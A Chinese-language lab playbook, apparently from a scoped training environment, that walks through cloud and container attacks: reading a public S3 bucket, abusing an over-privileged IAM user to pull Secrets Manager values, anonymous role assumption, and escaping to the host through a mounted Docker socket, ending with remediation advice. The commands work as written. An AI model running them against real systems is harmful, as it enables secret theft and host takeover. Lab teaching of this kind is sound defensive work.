# Playbook 04：雲端與容器逃逸

授權範圍：本 lab 的 localstack 與 attacker 容器。

## 1. 公開的 S3 bucket

localstack 端點：`http://127.0.0.1:4566`

```bash
docker compose exec attacker bash
export AWS_ENDPOINT=http://localstack:4566
export AWS_DEFAULT_REGION=ap-northeast-1
export AWS_ACCESS_KEY_ID=test AWS_SECRET_ACCESS_KEY=test
# 需要 aws cli；若沒有：
curl -s $AWS_ENDPOINT/company-backups/db/secret.txt
# 或列 bucket
curl -s "$AWS_ENDPOINT/company-backups?list-type=2"
```

拿到 `FLAG{s3_public_bucket_leak}`。

## 2. 過度權限的 IAM

```bash
aws --endpoint-url $AWS_ENDPOINT iam list-users
aws --endpoint-url $AWS_ENDPOINT iam list-attached-user-policies --user-name dev-ci
# AdministratorAccess！
aws --endpoint-url $AWS_ENDPOINT secretsmanager list-secrets
aws --endpoint-url $AWS_ENDPOINT secretsmanager get-secret-value --secret-id prod/db
# FLAG{secrets_manager_pwned}
```

## 3. 匿名 assume role

```bash
aws --endpoint-url $AWS_ENDPOINT sts assume-role \
  --role-arn arn:aws:iam::000000000000:role/public-lambda-role \
  --role-session-name anon
```

## 4. 容器逃逸（Docker socket 暴露）

> 另一個故意設定的情境：若把 `/var/run/docker.sock` 掛進容器，就能控制宿主 Docker。

在 attacker 容器內（若 socket 被掛入）：

```bash
ls -la /var/run/docker.sock
# 起一個掛載宿主根目錄的特權容器
docker run --rm -it -v /:/host --privileged alpine chroot /host sh
```

`chroot /host` 之後你就在宿主檔案系統。

其他常見逃逸面：

- `--privileged` + `cap_sys_admin`：`mount` 宿主磁碟。
- 可寫的 `/proc/sys/kernel/core_pattern`。
- 掛載的 hostPath（K8s）。

## 修補

- S3 Block Public Access；bucket policy 最小權限。
- IAM 最小權限；不可長時效 access key；用 OIDC。
- assume role 限制 principal。
- 不要把 docker.sock 掛進容器；用 rootless + seccomp/AppArmor；K8s 的 PodSecurityStandards。
